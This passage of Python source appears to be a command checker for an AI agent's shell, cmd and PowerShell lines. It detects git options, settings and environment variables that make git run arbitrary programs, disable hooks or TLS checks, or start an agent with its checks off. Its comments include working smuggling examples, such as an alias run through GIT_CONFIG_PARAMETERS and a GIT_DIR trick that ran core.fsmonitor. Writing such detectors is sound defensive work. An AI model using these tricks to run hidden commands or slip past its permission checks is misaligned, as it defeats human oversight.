    if not value:
        return []
    if _GIT_PROGRAM_SETTING.fullmatch(key):
        # The path of one program (mergetool.<tool>.path ...), or the name of a remote helper, which git runs
        # as git-remote-<name>: one word, which no shell reads.
        return [_quoted(("git-remote-" if _GIT_HELPER_SETTING.fullmatch(key) else "") + value, "bash")]
    if not _GIT_COMMAND_SETTING.fullmatch(key):
        return []
    if _GIT_UPDATE_SETTING.fullmatch(key) and not value.startswith("!"):
        return []  # checkout, rebase, merge or none
    if key.lower().startswith("alias.") and not value.startswith("!"):
        return ["git " + value]
    return [value[1:] if value.startswith("!") else value]


@dataclass(frozen=True)
class _GitOptions:
    """The options of one git subcommand whose value is a program it runs: their long names, which git takes
    by any start of the name (a start that two options share is one git refuses), and the short letter of
    one, with the short letters that take a value of their own, which end a group of letters."""

    names: tuple[str, ...]
    letter: str = ""
    with_value: str = ""
    attached_only: str = ""  # letters whose value, if any, is the rest of their word (rebase -S<keyid>)
    stuck: bool = False  # the program is given only stuck to its option (grep -O<pager>); alone, it names none


# git subcommands given a program to run in an option, from each one's page on git-scm.com (read 2026-12-07):
# clone -u/--upload-pack, fetch, pull and ls-remote --upload-pack ("the command run on the other end", which
# for a repository on this machine is run here, by the shell), push --receive-pack and --exec, archive --exec,
# fetch-pack --upload-pack/--exec and send-pack --receive-pack/--exec ("Same as"), rebase -x/--exec ("one or
# more shell commands"), difftool -x/--extcmd ("runs <command> $LOCAL $REMOTE"). Each network subcommand is
# held to --exec too: git takes it as a hidden name for the same option in some of them, and a git that
# does not know it refuses the line, so reading its value as a command costs nothing. Read on 2026-12-08:
# grep -O[<pager>] and --open-files-in-pager[=<pager>] ("Open the matching files in the pager ... if
# specified, it must be stuck to the option without a space"), filter-branch's --setup and its seven
# filters, each "<command>" ("The argument is evaluated in shell"), and instaweb -d/--httpd ("The HTTP
# daemon command-line that will be executed"), daemon --access-hook=<path> ("run an external command").
_GIT_COMMAND_OPTIONS = {
    "grep": _GitOptions(("open-files-in-pager",), "O", "efABCm", stuck=True),
    "filter-branch": _GitOptions(("setup", "env-filter", "tree-filter", "index-filter", "parent-filter",
                                  "msg-filter", "commit-filter", "tag-name-filter")),
    "instaweb": _GitOptions(("httpd",), "d", "pbm"),
    "daemon": _GitOptions(("access-hook",)),
    "clone": _GitOptions(("upload-pack", "exec"), "u", "objc"),
    "fetch": _GitOptions(("upload-pack", "exec")),
    "pull": _GitOptions(("upload-pack", "exec")),
    "ls-remote": _GitOptions(("upload-pack", "exec")),
    "push": _GitOptions(("receive-pack", "exec")),
    "archive": _GitOptions(("exec",)),
    "fetch-pack": _GitOptions(("upload-pack", "exec")),
    "send-pack": _GitOptions(("receive-pack", "exec")),
    "rebase": _GitOptions(("exec",), "x", "sXC", "S"),
    "difftool": _GitOptions(("extcmd",), "x", "t"),
}
# git send-email's options that name a command it runs ("Specify a command to run to send the email",
# "a command to execute once per patch file"; its page, read 2026-12-08), each with the shortest start of
# its name that it is taken by. send-email reads its options with Perl's Getopt::Long, which takes any start
# of a name that begins no other, with one dash or two and in any case: --sendmail-c, --sendm, --he. The
# starts are measured against the options on its page (read 2026-12-09): "--to" and "--cc" are options of
# their own, "--to-c" and "--cc-c" also begin --to-cover and --cc-cover, and "--send" begins --sender.
_GIT_SEND_EMAIL_COMMANDS = {"sendmail-cmd": "sendm", "to-cmd": "to-cm", "cc-cmd": "cc-cm", "header-cmd": "he"}
# --smtp-server takes a host, or "the full pathname of a sendmail-like program", which it runs.
_GIT_SMTP_SERVER = "smtp-server"
# git clone's -c/--config, whose value is a setting (_git_settings).
_GIT_CLONE_CONFIG = _GitOptions(("config",), "c", "obuj")
# git init's and git clone's option that puts the git folder elsewhere, leaving a ".git" file that names it.
_GIT_SEPARATE_FOLDER = _GitOptions(("separate-git-dir",))


def _git_option_values(words: list[str], options: _GitOptions) -> list[str]:
    """The values these options are given in a git subcommand's words: --name=x, --name x, a start of the
    name, -Lx, -L x, and the letter at the end of a group of letters (-qL x). An option whose value must be
    stuck to it (options.stuck) gives "" when it stands alone."""
    values: list[str] = []
    i = 0
    while i < len(words):
        word = words[i]
        following = words[i + 1] if i + 1 < len(words) else None
        i += 1
        if word in ("--", "--end-of-options"):
            break  # the rest are not options
        if word.startswith("--"):
            name, equals, value = word[2:].partition("=")
            if name and any(full.startswith(name) for full in options.names):
                if not equals and not options.stuck:
                    if following is None:
                        continue
                    value, i = following, i + 1
                values.append(value)
        elif word.startswith("-") and len(word) > 1 and options.letter:
            for at, letter in enumerate(word[1:], start=2):
                if letter in options.attached_only:
                    break
                if letter == options.letter or letter in options.with_value:
                    value = word[at:]
                    if letter == options.letter and options.stuck:
                        values.append(value)
                        break
                    if not value and following is not None:
                        value, i = following, i + 1
                    if letter == options.letter and value:
                        values.append(value)
                    break
    return values


def _git_option_command_texts(words: list[str]) -> list[str]:
    """The command lines a git subcommand is given to run in its own words (_GIT_COMMAND_OPTIONS), and those
    of git submodule foreach <command> ("Evaluate an arbitrary shell command in each checked out submodule")
    and git bisect run <cmd> [<arg>...] (git-submodule's and git-bisect's pages, read 2026-12-07). Also, from
    their pages as read on 2026-12-08: git merge-index [-o] [-q] <merge-program>, which is handed the files
    to merge, and git for-each-repo --config=<config> [--] <arguments>, which runs "git -C <repo>
    <arguments>" and is read as git given those arguments."""
    following = words[len(_leading_options(words, _GIT_OPTIONS_WITH_VALUE)):]
    if not following:
        return []
    subcommand, rest = following[0].lower(), following[1:]
    if subcommand in _GIT_COMMAND_OPTIONS:
        return [value for value in _git_option_values(rest, _GIT_COMMAND_OPTIONS[subcommand]) if value]
    if subcommand == "send-email":
        return _send_email_command_texts(rest)
    if subcommand == "merge-index":
        return [_quoted(word, "bash") for word in rest if word and not word.startswith("-")][:1]
    if subcommand == "for-each-repo":
        at = 0  # past its own --config <config>, --config=<config> and --keep-going, and one "--"
        while at < len(rest) and rest[at] != "--" and len(rest[at]) > 2 and (
                "--config".startswith(rest[at].partition("=")[0]) or "--keep-going".startswith(rest[at])):
            at += 1 if "=" in rest[at] or "--keep-going".startswith(rest[at]) else 2
        arguments = rest[at + 1:] if rest[at:at + 1] == ["--"] else rest[at:]
        return [" ".join(["git", *(_quoted(word, "bash") for word in arguments)])] if arguments else []
    if subcommand not in ("submodule", "bisect"):
        return []
    action = "foreach" if subcommand == "submodule" else "run"
    rest = rest[next((i for i, word in enumerate(rest) if not word.startswith("-")), len(rest)):]
    if rest[:1] != [action]:
        return []
    rest = rest[next((i for i, word in enumerate(rest[1:], 1) if not word.startswith("-")), len(rest)):]
    if not rest:
        return []
    # One word of foreach is a shell command line; more words, and bisect run's, are a program and its words.
    if subcommand == "submodule" and len(rest) == 1:
        return rest
    return [" ".join(_quoted(word, "bash") for word in rest)]


# Environment variables whose value is a program git runs (git's page, read 2026-12-07): GIT_PAGER (which
# overrides PAGER), GIT_EDITOR (which overrides EDITOR and VISUAL), GIT_SEQUENCE_EDITOR, GIT_SSH and
# GIT_SSH_COMMAND ("interpreted by the shell"), GIT_ASKPASS, GIT_EXTERNAL_DIFF, and GIT_PROXY_COMMAND, which
# overrides core.gitProxy (git-config's page). The plain PAGER, EDITOR and VISUAL count too: git runs them
# when its own are not set. Windows does not mind the case of a variable's name, so neither does this.
# SSH_ASKPASS is the program git falls back to for a password when core.askPass and GIT_ASKPASS are not set
# (core.askPass in git-config's page, read 2026-12-08).
_GIT_PROGRAM_VARIABLES = frozenset({
    "git_pager", "git_editor", "git_sequence_editor", "git_ssh", "git_ssh_command", "git_askpass",
    "git_external_diff", "git_proxy_command", "pager", "editor", "visual", "ssh_askpass",
    # and (0.69) MANPAGER, which man runs in place of PAGER.
    "manpager",
})
# GIT_CONFIG_COUNT with GIT_CONFIG_KEY_<n> and GIT_CONFIG_VALUE_<n> add settings as git -c does (git-config's
# page, read 2026-12-07); GIT_CONFIG_GLOBAL and GIT_CONFIG_SYSTEM name the files git takes its global and
# system settings from, which the reader cannot see into, as it cannot see into an included file.
_GIT_CONFIG_PAIR = LazyPattern(r"git_config_(key|value)_(\d{1,9})", re.IGNORECASE)
_GIT_CONFIG_FILE_VARIABLES = frozenset({"git_config_global", "git_config_system"})
_NO_FILE = frozenset({"", "/dev/null", "nul"})  # a configuration file that holds nothing
# GIT_DIR names the git folder git works in, and GIT_COMMON_DIR the one a linked worktree shares; git reads
# the configuration in it (git's page and gitrepository-layout, read 2026-12-10). One named ".git" is
# protected wherever it stands (.git/config, .git/hooks); any other one holds a configuration the agent may
# have written, which the reader cannot see: GIT_DIR=cfg, and git --git-dir=cfg (_git_folder_options), ran
# the core.fsmonitor of a cfg/config written in the same session under git 2.53 (2026-12-09).
_GIT_FOLDER_VARIABLES = frozenset({"git_dir", "git_common_dir"})
# GIT_CONFIG_PARAMETERS is how git hands the settings of its -c options to the git commands it starts: a
# git that finds it set takes those settings as its own ("GIT_CONFIG_PARAMETERS=\"'alias.x=!id'\" git x"
# ran id under git 2.53 on 2026-12-08). Its quoting is git's own, so a line that sets it is unreadable.
_GIT_PARAMETERS_VARIABLE = "git_config_parameters"
# A ${NAME:=text} or ${NAME=text} in a word sets NAME to the text when it is not set (or is empty).
_DEFAULT_ASSIGNMENT = LazyPattern(r"\$\{([A-Za-z_][A-Za-z0-9_]*):?=")
_MAX_DEFAULTS = 8  # of those that set one of git's variables in one simple command; more is unreadable
# read's options that take a value (help read): the words after them are not names it sets.
_READ_OPTIONS_WITH_VALUE = frozenset({"-a", "-d", "-i", "-n", "-N", "-p", "-t", "-u"})
# PowerShell's cmdlets that set an item of the env: drive (Set-Item env:NAME value, New-Item env:NAME -Value
# value, Set-Content env:NAME value), and a word that names that drive, with the item after it if it has one.
_ENV_DRIVE_SETTERS = frozenset({"set-item", "si", "new-item", "ni", "set-content", "sc", "add-content", "ac"})
_ENV_DRIVE_WORD = LazyPattern(r"(?:-(?:literal)?path:)?env:[\\/]?(.*)", re.IGNORECASE | re.DOTALL)
_DOTNET_SET_VARIABLE = LazyPattern(r"\[(system\.)?environment\]::setenvironmentvariable", re.IGNORECASE)


def _is_git_variable(lowered: str) -> bool:
    """Whether a variable (its name lowercased) is one git runs a program or takes its settings from."""
    return (lowered in _GIT_PROGRAM_VARIABLES or lowered in _GIT_CONFIG_FILE_VARIABLES
            or lowered in _GIT_FOLDER_VARIABLES or lowered == _GIT_PARAMETERS_VARIABLE
            or _GIT_CONFIG_PAIR.fullmatch(lowered) is not None)


def _a_git_folder(value: str) -> bool:
    """Whether a folder git is told to work in is one named ".git" (its last part, a separator, dots or
    blanks after it left out, as Windows leaves them out), or nothing (GIT_DIR=)."""
    last = re.split(r"[\\/]", value.rstrip("\\/"))[-1]
    return not value or last.rstrip(". ").lower() == ".git"


# The folders git takes its global configuration from: $XDG_CONFIG_HOME/git/config and $HOME/.gitconfig,
# and on Windows %USERPROFILE%\.gitconfig when HOME is not set (git-config's page; git 2.53 on Windows,
# 2026-12-09, read USERPROFILE's file and not HOMEDRIVE's or HOMEPATH's). Set to another folder on a line
# that runs git, they make git read a configuration the reader cannot see, as GIT_CONFIG_GLOBAL does; set
# to the home folder itself (or to nothing) they change nothing (_keeps_the_home).
_HOME_VARIABLES = frozenset({"home", "xdg_config_home", "userprofile"})
# The home folder as each shell expands it, and only as the shell that reads the line expands it: git is
# handed any other spelling as it is written, and takes it for a folder of that name in the project
# ("HOME='~' git log" read ./~/.gitconfig under git 2.53, 2026-12-09). Bash's "~" counts only where the
# shell expands it (_tildes_left_as_written); PowerShell expands no "~" and cmd no "~" or "$HOME", and
# cmd's "%HOME%" stays as it is written where HOME is not set, which on Windows it usually is not. cmd's
# lines are read as Bash's, so no spelling of cmd's counts.
_HOME_SPELLINGS = {
    "bash": frozenset({"~", "$home", "${home}", "$userprofile", "${userprofile}"}),
    "powershell": frozenset({"$home", "${home}", "$env:home", "${env:home}", "$env:userprofile",
                             "${env:userprofile}"}),
}
# The builtins whose NAME=value words are assignments, where bash, zsh and sh expand a "~" after the "=".
# After env, sudo or any other program such a word is an argument, where zsh and sh leave the "~" as it is.
_DECLARATIONS = frozenset({"export", "readonly", "declare", "typeset", "local"})
# The names bash's for and select loops set, and the builtins whose -n makes a name stand for another
# variable (a nameref: "declare -n r=GIT_PAGER; r=x" sets GIT_PAGER).
_LOOPS = frozenset({"for", "select"})
_NAMEREF_SETTERS = frozenset({"declare", "typeset", "local"})
# Bash's builtins that run the builtin named after them: "builtin printf -v X", "command -p read X".
_BUILTIN_RUNNERS = frozenset({"builtin", "command"})


def _watched(lowered: str) -> bool:
    """Whether a variable (its name lowercased) is one git runs a program or takes its settings from, one
    that names the folder of git's global configuration, or one that starts an agent program with its
    checks off or with another folder of settings (_AGENT_VARIABLES), or one that switches the repository's
    hooks off (_HOOK_SKIPPING_VARIABLES), or one that switches certificate checks off (_TLS_OFF_VARIABLES), or
    one that names a package registry (_REGISTRY_VARIABLES)."""
    return (_is_git_variable(lowered) or lowered in _HOME_VARIABLES or lowered in _AGENT_VARIABLES
            or lowered in _HOOK_SKIPPING_VARIABLES or lowered in _TLS_OFF_VARIABLES
            or lowered.upper() in _REGISTRY_VARIABLES)


def _keeps_the_home(name: str, value: str | None, shell: str) -> bool:
    """Whether a home variable set to this value leaves git's global configuration where it was: the home
    folder itself, as the shell expands it, $HOME/.config for XDG_CONFIG_HOME, or nothing.

    The value is read with the marks of how it was quoted (_quoting_marked). The variable that names the
    home must be written unquoted, or wholly inside double quotes ("$HOME"); a "~" unquoted, with nothing
    quoted right after it ("~'/'" is no home: the shell expands a "~" only up to an unquoted "/")."""
    if value is None:
        return False
    pairs = _quoting_of(value)
    plain = "".join(ch for ch, _ in pairs).lower()
    if plain.rstrip("/\\") in _NO_FILE:
        return True
    following = None  # the separator right after the home's spelling, if there is one
    while pairs and pairs[-1][0] in "/\\":
        following = pairs.pop()
    if name.lower() == "xdg_config_home":
        tail = "".join(ch for ch, _ in pairs[-8:]).lower()
        if len(pairs) < 9 or tail[1:] != ".config" or tail[:1] not in ("/", "\\"):
            return False
        following = pairs[-8]
        del pairs[-8:]
        while pairs and pairs[-1][0] in "/\\":
            following = pairs.pop()
    spelled = "".join(ch for ch, _ in pairs).lower()
    marks = {mark for _, mark in pairs}
    if spelled not in _HOME_SPELLINGS[shell]:
        return False
    if spelled == "~":
        return marks == {""} and (following is None or following[1] == "")
    return marks in ({""}, {_DOUBLE_QUOTED})


def _name_and_value(word: str) -> tuple[str, str]:
    """The name and the text of an assignment word: NAME=text, NAME+=text, NAME[0]=text."""
    return word.partition("=")[0].rstrip("+").partition("[")[0], word.partition("=")[2]


def _assigned_in_bash(words: list[str]) -> list[tuple[str, str]]:
    """The variables a simple command's words set by an assignment, as (name, text). An assignment sets a
    variable at the start and after the programs that set one (export GIT_PAGER=x, env GIT_PAGER=x git log,
    sudo GIT_EDITOR=x git commit); elsewhere "EDITOR=x" is a word (git commit -m EDITOR=x).

    env and sudo may stand anywhere in the words (xargs env ..., find -exec env ...), and their own options
    are read as _after_wrapper reads them: before, the value of one (env -u X, sudo -u root) was taken for
    the program, and the variables after it were not read. Where the options of such a word cannot be read
    it is no wrapper standing where a program does (that would have made the line unreadable already), and
    the words after it are read as they were. Every assignment among the words of export, declare, typeset,
    readonly and local counts, a bare name before it or not (export A GIT_PAGER=x)."""
    assigned: list[tuple[str, str]] = []
    setting = True  # an assignment here sets a variable
    to_the_end = False  # the words belong to a builtin that sets variables: so does every one after it
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if _ASSIGNMENT.match(word):
            if setting:
                assigned.append(_name_and_value(word))
        elif not word.startswith("-") and not to_the_end:
            name = _program_name(word)
            setting = name in _VARIABLE_SETTERS
            to_the_end = setting and name not in _WRAPPERS_THAT_SET_VARIABLES
            if name in _WRAPPERS_THAT_SET_VARIABLES:
                try:
                    found = _after_wrapper(name, words[i:])
                except Unreadable:
                    continue
                own = words[i:] if found is None else found[1]
                assigned.extend(_name_and_value(own_word) for own_word in own if _ASSIGNMENT.match(own_word))
                i += len(own)
                setting = False
    return assigned


def _defaults_set(words: list[str]) -> list[tuple[str, str]]:
    """The git variables a ${NAME:=text} or ${NAME=text} in the words sets, as (name, text), found in one
    pass over each word. More than _MAX_DEFAULTS of them is unreadable: each text is read as a command.

    Bash keeps "${NAME:=a b}" as one word up to its closing brace even unquoted, where the reader has split
    it at the spaces: one that sets one of these variables and is not closed in its word is unreadable."""
    found: list[tuple[str, str]] = []
    for word in words:
        if "${" not in word:
            continue
        opened: list[tuple[str, int] | None] = []  # for each "${" not closed yet: the name it sets, and where
        i = 0
        while i < len(word):
            if word.startswith("${", i):
                setter = _DEFAULT_ASSIGNMENT.match(word, i)
                opened.append(None if setter is None else (setter.group(1), setter.end()))
                i = i + 2 if setter is None else setter.end()
                continue
            if word[i] == "}" and opened:
                setter = opened.pop()
                if setter is not None and _watched(setter[0].lower()):
                    if len(found) >= _MAX_DEFAULTS:
                        raise Unreadable(f"it sets git's variables in more than {_MAX_DEFAULTS} ${{NAME:=text}}")
                    found.append((setter[0], word[setter[1]:i]))
            i += 1
        if any(setter is not None and _watched(setter[0].lower()) for setter in opened):
            raise Unreadable("a ${NAME:=text} that sets a variable git runs a program from (or takes its settings "
                             "from) holds text the reader cannot follow")
    return found


def _loop_values(words: list[str]) -> list[tuple[str, str | None]]:
    """The values a for or select loop's header sets a watched variable to (for NAME in a b; select NAME in
    a b), each as (name, text); None for "for NAME" with no "in", which loops over the arguments. More than
    _MAX_DEFAULTS of them is unreadable: each is read as a command."""
    rest = list(words)
    while rest and rest[0] in _KEYWORDS:
        rest.pop(0)  # "do for x in ...", "then for x in ..."
    if len(rest) < 2 or rest[0] not in _LOOPS or not _watched(rest[1].lower()):
        return []
    if rest[2:3] != ["in"]:
        return [(rest[1], None)]
    if len(rest) - 3 > _MAX_DEFAULTS:
        raise Unreadable(f"a loop sets a variable git runs a program from to more than {_MAX_DEFAULTS} texts")
    return [(rest[1], value) for value in rest[3:]]


def _check_namerefs(words: list[str]) -> None:
    """Refuse (Unreadable) a nameref the reader cannot follow: declare, typeset or local with -n makes a
    name stand for another variable, and an assignment to the name then sets that one ("declare -n
    r=GIT_PAGER; r=x"; with no value, the first assignment to it says which). One that names a watched
    variable, is one, has no value, or a value that is no plain name ($1) is unreadable."""
    rest = _past_keywords(words, "bash")
    if not rest or _program_name(rest[0]) not in _NAMEREF_SETTERS:
        return
    options = [word for word in rest[1:] if word.startswith("-")]
    if not any("n" in option[1:] for option in options if not option.startswith("--")):
        return
    for word in rest[1:]:
        if word.startswith(("-", "+")):
            continue
        name, equals, value = word.partition("=")
        if (not equals or not _VARIABLE_NAME.fullmatch(value) or _watched(name.lower())
                or _watched(value.lower())):
            raise Unreadable("a name is made to stand for another variable (declare -n) that the reader cannot "
                             "follow")


# setx's switches that take a value (setx /?: /s computer, /u user, /p password, /k a registry value to set the
# variable from, /f a file to read, /a and /r a place in it, /d its delimiters); /m (the machine's environment)
# and /x take none. Its variable is its first other word, and the value the word after that.
_SETX_SWITCHES_WITH_VALUE = frozenset({"/s", "/u", "/p", "/k", "/f", "/a", "/r", "/d"})


def _setx_setting(words: list[str]) -> tuple[str, str | None] | None:
    """The variable setx sets and its text, as (name, text): the text None where it comes from the registry
    (/k) or is not given; None where setx is given no variable. Its switches may stand anywhere among its
    words (setx /M NAME text, setx NAME text /M), in either case."""
    plain: list[str] = []
    skip = False
    for word in words:
        if skip:
            skip = False
        elif word.startswith("/") and len(word) > 1 and word[1:].isalpha():
            skip = word.lower() in _SETX_SWITCHES_WITH_VALUE
        else:
            plain.append(word)
    if not plain:
        return None
    return plain[0], (plain[1] if len(plain) > 1 and "/k" not in (word.lower() for word in words) else None)


def _set_by_a_program(words: list[str], shell: str) -> list[tuple[str, str | None]]:
    """The variables a simple command sets through its program, as (name, text): printf -v NAME, read NAME
    (with builtin or command before either), cmd's set NAME=text and set /p NAME=, and Windows' setx NAME
    text. The text is None where the reader cannot say what it is: a printf format that puts its arguments
    together in any way but one "%s", and what read and set /p take from their input. cmd's set takes the
    rest of its line, spaces and all, which its text read as Bash's has split into words."""
    rest = list(words)
    while shell == "bash" and rest and _ASSIGNMENT.match(rest[0]):
        rest.pop(0)
    while shell == "bash" and rest and _program_name(rest[0]) in _BUILTIN_RUNNERS:
        rest.pop(0)
        while rest and rest[0] in ("-p", "--"):
            rest.pop(0)  # command -p printf ...: the builtin all the same
    if not rest:
        return []
    program, rest = _program_name(rest[0]), rest[1:]
    if program == "setx":
        setting = _setx_setting(rest)
        return [setting] if setting is not None else []
    if shell != "bash":
        return []
    if program == "set" and rest:
        if rest[0].lower() == "/p" and len(rest) > 1:
            return [(rest[1].partition("=")[0], None)]
        if "=" in rest[0] and not rest[0].startswith(("-", "+", "/")):
            name, _, value = rest[0].partition("=")
            return [(name, " ".join([value, *rest[1:]]))]
        return []
    if program == "printf" and rest and rest[0].startswith("-v"):
        name, rest = (rest[0][2:], rest[1:]) if len(rest[0]) > 2 else (rest[1] if len(rest) > 1 else "", rest[2:])
        if not rest:
            return [(name, "")]
        if rest[0] == "%s" and len(rest) == 2:
            return [(name, rest[1])]
        return [(name, rest[0] if len(rest) == 1 and "%" not in rest[0] and "\\" not in rest[0] else None)]
    if program == "read":
        return [(name, None) for name in _positional(rest, _READ_OPTIONS_WITH_VALUE)]
    return _set_by_a_sandbox([program, *rest])


def _set_by_a_sandbox(words: list[str]) -> list[tuple[str, str | None]]:
    """The variables the launchers that set them for the program they run set, wherever one stands among
    the words (nice bwrap ..., sudo systemd-run ...), as env's and sudo's are read: systemd-run -E NAME=value,
    bwrap --setenv NAME value, firejail --env=NAME=value. Where a word that names one is followed by words
    it would refuse, it is no launcher that runs (that would have made the line unreadable already)."""
    found: list[tuple[str, str | None]] = []
    for at, word in enumerate(words):
        reader = _ENVIRONMENT_READERS.get(_program_name(word))
        if reader is not None:
            try:
                found.extend(reader(words[at + 1:]))
            except Unreadable:
                continue
    return found


def _firejail_environment(words: list[str]) -> list[tuple[str, str]]:
    """The variables firejail sets for the program it runs: --env=NAME=value among its own options."""
    found = []
    for word in words:
        if word == "--" or not word.startswith("-") or word == "-":
            break
        option, _, setting = word.partition("=")
        name, equals, value = setting.partition("=")
        if option == "--env" and equals:
            found.append((name, value))
    return found


_ENVIRONMENT_READERS = {"systemd-run": _systemd_environment, "bwrap": lambda words: _bwrap_options(words)[1],
                        "firejail": _firejail_environment}


def _set_in_powershell(words: list[str], groups: tuple[str, ...]) -> list[tuple[str, str | None]]:
    """The variables a PowerShell statement sets, as (name, text): $env:NAME = 'text', an item of the env:
    drive set by a cmdlet (Set-Item env:NAME text, New-Item -Path env: -Name NAME -Value text), and
    [Environment]::SetEnvironmentVariable('NAME', 'text'). The text is None where the statement names the
    variable and shows no text for it (one taken from the pipeline). A name that is itself a variable is
    not followed. An assignment may set several variables ($a, $env:NAME = 'x', 'text'), and a foreach
    loop sets its variable to each item ($env:NAME in 'x', 'text'): _powershell_assigned."""
    assigned: list[tuple[str, str | None]] = _powershell_assigned(words)
    if words and _program_name(words[0]) in _ENV_DRIVE_SETTERS:
        rest = words[1:]
        items = [found.group(1) for word in rest if (found := _ENV_DRIVE_WORD.fullmatch(word)) is not None]
        if items:
            names = [item for item in items if item] or [word for word in rest if _is_git_variable(word.lower())]
            texts = [word for word in rest if not word.startswith("-") and word not in names
                     and _ENV_DRIVE_WORD.fullmatch(word) is None]
            assigned.extend((name, text) for name in names for text in texts or [None])
    if any(_DOTNET_SET_VARIABLE.search(word) for word in words):
        for at, word in enumerate(groups):
            if _watched(word.lower()):
                assigned.append((word, groups[at + 1] if at + 1 < len(groups) else None))
    return assigned


def _powershell_assigned(words: list[str]) -> list[tuple[str, str | None]]:
    """What a PowerShell assignment, or a foreach loop's header (read as a statement of its own), sets
    the watched variables among its targets to, as (name, text).

    The targets are one variable or several, with commas between ($a, $env:B = ...); the value is one
    word, or a list of them with commas between, and each target may get any item of the list or the
    whole list (PowerShell gives the last target what is left of it, and an array set into an environment
    variable is its items with spaces between): each of those is a text. Any other value is a command
    whose output is set (Get-Content x), or a ( ) group, which the reader cannot follow: None. A
    statement with no watched variable among its targets gives nothing (a "$x = ..." of the script's own)."""
    if not words or not words[0].startswith("$"):
        return []
    at = next((at for at, word in enumerate(words) if "=" in word or word.lower() == "in"), None)
    if at is None:
        return []
    head, _, tail = words[at].partition("=")
    if words[at].lower() == "in":
        if at == 0:
            return []
        left, right = words[:at], words[at + 1:]
    else:
        left, right = [*words[:at], head], ([tail] if tail else []) + words[at + 1:]
    targets = [target.strip() for target in " ".join(left).split(",")]
    found = [_POWERSHELL_VARIABLE.fullmatch(target) for target in targets]
    if not all(found):
        return []
    names = [name for name in (match.group(1) for match in found if match) if _watched(name.lower())]
    if not names:
        return []
    # No word at all: the value is a ( ) group, which the splitter reads as a statement of its own.
    if not right or any(_GROUP in word for word in right) or len(right) > 1 and any(
            not (before.endswith(",") or after.startswith(",")) for before, after in zip(right, right[1:])):
        return [(name, None) for name in names]
    items = [item.strip() for word in right for item in word.split(",") if item.strip()]
    texts = list(dict.fromkeys([*items, " ".join(items)])) if items else [""]
    if len(texts) > _MAX_DEFAULTS:
        raise Unreadable(f"a variable git runs a program from is set to a list of more than {_MAX_DEFAULTS} texts")
    return [(name, text) for name in names for text in texts]


def _send_email_command_texts(words: list[str]) -> list[str]:
    """The commands git send-email is given in its own options (_GIT_SEND_EMAIL_COMMANDS), whole or
    shortened, up to a "--"; and a program --smtp-server names by its full path, as a program word."""
    texts: list[str] = []
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if word == "--":
            break
        if not word.startswith("-") or word == "-":
            continue
        written, equals, value = (word[2:] if word.startswith("--") else word[1:]).partition("=")
        written = written.lower()
        command = any(full.startswith(written) and written.startswith(least)
                      for full, least in _GIT_SEND_EMAIL_COMMANDS.items())
        if not command and written != _GIT_SMTP_SERVER:
            continue
        if not equals:
            if i >= len(words):
                break
            value, i = words[i], i + 1
        if command and value:
            texts.append(value)
        elif not command and (value.startswith(("/", "\\", "~")) or re.match(r"[A-Za-z]:[\\/]", value)):
            texts.append(_quoted(value, "bash"))
    return texts


def _git_grep_opens_a_pager(words: Iterable[str]) -> bool:
    """Whether a git command's words are a git grep given -O or --open-files-in-pager, with a pager or
    without: it then runs a program on the files it finds, and is no command that only reads."""
    words = list(words)
    following = words[len(_leading_options(words, _GIT_OPTIONS_WITH_VALUE)):]
    return [word.lower() for word in following[:1]] == ["grep"] and bool(
        _git_option_values(following[1:], _GIT_COMMAND_OPTIONS["grep"]))


def _assignments(words: list[str], shell: str, groups: tuple[str, ...]) -> list[tuple[str, str | None]]:
    """Every variable a simple command's words set, by any of the ways _git_variable_texts reads, as (name,
    text); the text None where the reader cannot say what it is."""
    assigned: list[tuple[str, str | None]] = []
    if shell == "bash":
        assigned.extend(_loop_values(words))
    words = _past_keywords(words, shell)
    if shell == "powershell":
        assigned.extend(_set_in_powershell(words, groups))
    else:
        assigned.extend(_assigned_in_bash(words))
        assigned.extend(_defaults_set(words))
    assigned.extend(_set_by_a_program(words, shell))
    return assigned


def _tildes_left_as_written(words: list[str]) -> list[str]:
    """A Bash command's words (read with their quoting marked) with the "~" after the "=" of each NAME=value
    word that is no assignment marked as left as it is (_LITERAL): bash, zsh and sh expand it in an
    assignment before the program and after the builtins of _DECLARATIONS (HOME=~ git, export HOME=~);
    zsh and sh leave it in the words of env, sudo and every other program (env HOME=~ git)."""
    found: list[str] = []
    before_the_program, declaring = True, False
    for word in words:
        if before_the_program and word in _BEFORE_ASSIGNMENT:
            pass  # if, then, do, { ... before an assignment
        elif _ASSIGNMENT.match(word):
            if not (before_the_program or declaring):
                name, _, value = word.partition("=")
                word = f"{name}={_LITERAL}{value}" if value.startswith("~") else word
        elif before_the_program:
            before_the_program = False
            declaring = _program_name(word) in _DECLARATIONS
        found.append(word)
    return found


def _home_is_moved(home_set: int, written: tuple[str, tuple[str, ...]], shell: str) -> bool:
    """Whether a simple command sets a home variable (_HOME_VARIABLES) to another folder than the home
    folder itself, read from its text as written (`written`: the segment and its PowerShell groups), where
    the quotes say what the shell expands (_keeps_the_home). home_set is how many such settings the
    ordinary reading found: a reading of the quotes that finds fewer could not follow one, which counts."""
    found = [(name, value) for name, value in _assigned_as_written(written, shell) if name.lower() in _HOME_VARIABLES]
    return len(found) < home_set or not all(_keeps_the_home(name, value, shell) for name, value in found)


def _assigned_as_written(written: tuple[str, tuple[str, ...]], shell: str) -> list[tuple[str, str | None]]:
    """What a simple command's assignments set, read from its text as written (the segment and its PowerShell
    groups): each text with the marks of how it was quoted (_quoting_marked), which say what the shell expands."""
    segment, groups = written
    if shell == "bash":
        words = _tildes_left_as_written(_bash_words(segment, quoting=True)[0])
    else:
        words = _powershell_words(segment, quoting=True)[0]
    return _assignments(words, shell, _group_words(groups, quoting=True))


def _keeps_the_agent_folder(value: str | None, folder: str, shell: str) -> bool:
    """Whether a variable that names the folder an agent program keeps its settings in (_AgentVariable.folder)
    is set to that program's own folder in the home folder ("~/.claude", "$HOME/.codex",
    "$env:USERPROFILE\\.copilot"), or to nothing, which leaves the program its own folder. The home folder
    is read as _keeps_the_home reads it, from the text with its quoting marks: "'~/.claude'" is a folder
    named "~" in the folder the program starts in. The folder's name must be spelled as the program spells it."""
    if value is None:
        return False
    pairs = _quoting_of(value)
    if not pairs:
        return True
    while pairs and pairs[-1][0] in "/\\":
        pairs.pop()
    size = len(folder)
    if len(pairs) <= size + 1 or "".join(ch for ch, _ in pairs[-size:]) != folder or pairs[-size - 1][0] not in "/\\":
        return False
    home = pairs[:-size]  # with the separator after it, which _keeps_the_home reads
    if "".join(ch for ch, _ in home).rstrip("/\\").lower() in _NO_FILE:
        return False  # "/.claude": a folder at the top of the drive
